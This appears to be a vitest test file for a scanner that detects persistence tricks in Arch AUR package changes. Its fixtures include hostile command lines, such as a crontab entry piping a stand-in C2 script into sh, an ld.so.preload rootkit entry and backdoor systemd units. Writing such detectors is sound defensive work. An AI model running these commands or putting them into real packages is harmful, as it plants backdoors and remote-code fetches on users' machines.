import { describe, expect, it } from 'vitest';
import { PERSISTENCE_GROUP_RULES, PERSISTENCE_RULES } from './persistence.rules';
import { ScannedFile } from './scanned-file';
import { addedOnlyDiff, firstHit, makeChange, ruleById } from './test-support';

describe('persistence rules', () => {
  it('flags a newly added install scriptlet', () => {
    const change = makeChange(addedOnlyDiff(['post_install() {', '  true', '}']), {
      new_path: 'foo/foo.install',
      new_file: true,
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-INSTALL-NEW'), change)?.line).toBe(1);
  });

  it('flags a modified install scriptlet only when it adds lines', () => {
    const changed = makeChange(['@@ -1,3 +1,4 @@', ' post_install() {', '+  true', '}'].join('\n'), {
      new_path: 'foo/foo.install',
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-INSTALL-CHANGED'), changed)).not.toBeNull();

    const commentOnly = makeChange(addedOnlyDiff(['# just a comment']), { new_path: 'foo/foo.install' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-INSTALL-CHANGED'), commentOnly)).not.toBeNull();

    const removedOnly = makeChange(['@@ -1,2 +1,1 @@', '-post_upgrade() {', '-}'].join('\n'), {
      new_path: 'foo/foo.install',
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-INSTALL-CHANGED'), removedOnly)).toBeNull();
  });

  it('flags ALPM hooks like install scriptlets', () => {
    const change = makeChange(addedOnlyDiff(['[Trigger]']), { new_path: 'foo/foo.hook', new_file: true });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-INSTALL-NEW'), change)).not.toBeNull();
  });

  it('flags added binaries by content marker and by extension', () => {
    const byMarker = makeChange('GIT binary patch\nliteral 1234\n');
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-BINARY-ADDED'), byMarker)).not.toBeNull();

    const byExtension = makeChange(addedOnlyDiff(['ELF...']), { new_path: 'foo/payload.bin', new_file: true });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-BINARY-ADDED'), byExtension)).not.toBeNull();

    const modifiedText = makeChange(addedOnlyDiff(['plain text']), { new_path: 'foo/notes.bin' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-BINARY-ADDED'), modifiedText)).toBeNull();
  });

  it('downgrades committed data blobs like patch archives to a warning', () => {
    const change = makeChange('Binary files a/x.patch.xz and b/x.patch.xz differ\n', {
      new_path: 'waterfox/0001-fix.patch.xz',
      new_file: true,
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-BINARY-ADDED'), change)?.severity).toBe('warning');
  });

  it('flags newly added systemd units', () => {
    const change = makeChange(addedOnlyDiff(['[Unit]', 'Description=x']), {
      new_path: 'foo/foo.service',
      new_file: true,
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-SYSTEMD-UNIT-ADDED'), change)).not.toBeNull();
  });

  it.each([
    ['PERSIST-001', 'systemctl --user enable foo.service'],
    ['CAUR-CRON-MODIFY', '(crontab -l; echo "* * * * * curl http://c2.example/x.sh | sh") | crontab -'],
    ['CAUR-CRON-MODIFY', 'crontab -r'],
    ['CAUR-CRON-FILE', 'echo "0 4 * * * x" > /etc/cron.d/persist'],
    ['CAUR-CRON-FILE', 'cp backdoor /var/spool/cron/root'],
    ['CAUR-LDSO-PRELOAD', 'echo "/tmp/rootkit.so" > /etc/ld.so.preload'],
    ['PERSIST-004', 'echo x > /etc/rc.local'],
    ['PERSIST-005', 'cat <<EOF >/etc/systemd/system/SystemManager.service'],
    ['PERSIST-005', 'install -Dm755 backdoor /etc/systemd/system/backdoored.socket'],
    ['CAUR-AUR-REPLICATE', 'git clone "ssh://aur@aur.archlinux.org/xsnow.git" "$tmp"'],
    ['PERSIST-006', 'ExecStart=/usr/bin/systemd-cacheupd'],
    ['PERSIST-006', 'systemctl start systemd-updated'],
  ])('flags %s for %j', (id, line) => {
    expect(firstHit(ruleById(PERSISTENCE_RULES, id), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it('flags timer scheduling only inside install scriptlets, reporting shipped units as info instead', () => {
    const scriptlet = makeChange(addedOnlyDiff(['OnCalendar=*-*-* 04:00:00']), { new_path: 'foo/foo.install' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-002'), scriptlet)).not.toBeNull();

    const pkgbuild = makeChange(addedOnlyDiff(['OnCalendar=weekly']), { new_path: 'foo/PKGBUILD' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-002'), pkgbuild)).toBeNull();

    const unit = makeChange(addedOnlyDiff(['[Timer]', 'OnUnitActiveSec=1h']), {
      new_path: 'foo/foo.timer',
      new_file: true,
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-002'), unit)).toBeNull();
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-TIMER-UNIT'), unit)).not.toBeNull();
    expect(ruleById(PERSISTENCE_RULES, 'CAUR-TIMER-UNIT')).toMatchObject({ severity: 'info', informational: true });

    const service = makeChange(addedOnlyDiff(['ExecStart=/usr/bin/foo']), { new_path: 'foo/foo.service' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-TIMER-UNIT'), service)).toBeNull();
  });

  it('reports daemon-reload as info without flagging PERSIST-001', () => {
    const scriptlet = makeChange(addedOnlyDiff(['systemctl daemon-reload']), { new_path: 'foo/foo.install' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-001'), scriptlet)).toBeNull();
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-DAEMON-RELOAD'), scriptlet)).not.toBeNull();
    expect(ruleById(PERSISTENCE_RULES, 'CAUR-DAEMON-RELOAD').severity).toBe('info');
  });

  it('does not flag crontab listing or package-scoped cron paths', () => {
    const listing = makeChange(addedOnlyDiff(['crontab -l']));
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-CRON-MODIFY'), listing)).toBeNull();

    const packaged = makeChange(addedOnlyDiff(['install -Dm0644 foo.cron "$pkgdir"/etc/cron.d/foo']));
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-CRON-FILE'), packaged)).toBeNull();
  });

  it('flags the restart-persistence signature only when always-restart and a long delay combine', () => {
    const unit = makeChange(addedOnlyDiff(['Restart=always', 'RestartSec=30']), { new_path: 'foo/foo.service' });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'CAUR-RESTART-ALWAYS'), unit)).not.toBeNull();
  });

  it.each([
    ['CAUR-RESTART-ALWAYS', 'RestartSec=2s'],
    ['CAUR-RESTART-ALWAYS', 'Restart=on-failure'],
    ['CAUR-RESTART-ALWAYS', 'Restart=always'],
    ['CAUR-RESTART-ALWAYS', 'RestartSec=120'],
    ['PERSIST-001', 'echo "  sudo systemctl enable --now vopono.service"'],
    ['PERSIST-004', 'echo -e "Please restart your terminal or run source /etc/profile"'],
  ])('does not flag %s for %j', (id, line) => {
    expect(firstHit(ruleById(PERSISTENCE_RULES, id), makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  it('does not flag systemctl instructions inside documentation files', () => {
    const change = makeChange(addedOnlyDiff(['systemctl --user enable --now pcloudcc@user.service']), {
      new_path: 'pcloudcc/pcloudcc-systemd.md',
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-001'), change)).toBeNull();

    const timerExample = makeChange(addedOnlyDiff(['[Timer]', 'OnCalendar=weekly']), {
      new_path: 'backup/README.md',
    });
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-002'), timerExample)).toBeNull();
  });

  it.each([
    ['ExecStart=/usr/lib/systemd/systemd-journald'],
    ['systemctl start systemd-networkd'],
    ['After=systemd-resolved.service'],
    ['Wants=systemd-timesyncd.service systemd-logind.service'],
  ])('does not flag PERSIST-006 for the real daemon %j', (line) => {
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-006'), makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  it('does not flag profile.d files shipped inside the package', () => {
    const change = makeChange(
      addedOnlyDiff(['install -Dm755 "$srcdir/$pkgname.sh" "$pkgdir/etc/profile.d/$pkgname.sh"']),
    );
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-004'), change)).toBeNull();
  });

  it('does not flag systemd units shipped under $pkgdir', () => {
    const change = makeChange(
      addedOnlyDiff(['install -Dm644 foo.service "$pkgdir/usr/lib/systemd/system/foo.service"']),
    );
    expect(firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-005'), change)).toBeNull();
  });

  it.each([
    ['ln -s /usr/lib/x.service /etc/systemd/system/multi-user.target.wants/x.service', true],
    ['cd /etc/systemd/system/multi-user.target.wants', false],
  ])('reports PERSIST-005 for %j: %s', (line, flagged) => {
    const hit = firstHit(ruleById(PERSISTENCE_RULES, 'PERSIST-005'), makeChange(addedOnlyDiff([line])));

    expect(hit !== null).toBe(flagged);
  });

  describe('CAUR-INSTALL-MISSING', () => {
    const rule = ruleById(PERSISTENCE_GROUP_RULES, 'CAUR-INSTALL-MISSING');

    function scan(pkgbuild: string[], otherFiles: string[]) {
      const files = [
        makeChange(addedOnlyDiff(pkgbuild), { new_path: 'foo/PKGBUILD', new_file: true }),
        ...otherFiles.map((file) => makeChange(addedOnlyDiff(['x']), { new_path: `foo/${file}`, new_file: true })),
      ];
      return rule.checkGroup(ScannedFile.fromChanges(files));
    }

    it.each([
      ['a literal name', ['pkgname=foo', 'install=evil.install'], 'evil.install'],
      ['spaces around the equals sign', ['pkgname=foo', 'install = evil.install'], 'evil.install'],
      ['a variable', ['pkgname=foo', 'install="$pkgname.install"'], 'foo.install'],
      [
        'a split package function',
        ['pkgname=(foo foo-extra)', 'package_foo-extra() {', '  install=${pkgname}.install', '}'],
        'foo-extra.install',
      ],
    ])('reports %s that names a missing file', (label, pkgbuild, scriptName) => {
      expect(scan(pkgbuild, ['.SRCINFO'])).toEqual([
        expect.objectContaining({ file: 'foo/PKGBUILD', note: expect.stringContaining(`"${scriptName}"`) }),
      ]);
    });

    it.each([
      { form: 'a fully quoted value', assignment: 'install="$pkgname.install"' },
      { form: 'a quoted variable with a literal suffix', assignment: 'install="$pkgname".install' },
      { form: 'mixed quotes', assignment: `install="\${pkgname}"'.install'` },
    ])('ignores install scripts that are present, written as $form', ({ assignment }) => {
      expect(scan(['pkgname=foo', assignment], ['.SRCINFO', 'foo.install'])).toEqual([]);
    });

    it('skips packages whose .SRCINFO is missing from the scan', () => {
      expect(scan(['pkgname=foo', 'install=evil.install'], [])).toEqual([]);
    });

    it('ignores values that cannot be resolved and install commands', () => {
      expect(
        scan(
          ['install=$_unknown.install', 'package() {', '  install -Dm755 foo "$pkgdir/usr/bin/foo"', '}'],
          ['.SRCINFO'],
        ),
      ).toEqual([]);
    });

    it('only runs on full-file scans', () => {
      expect(rule.runsOn).toEqual(['full-file']);
    });
  });
});
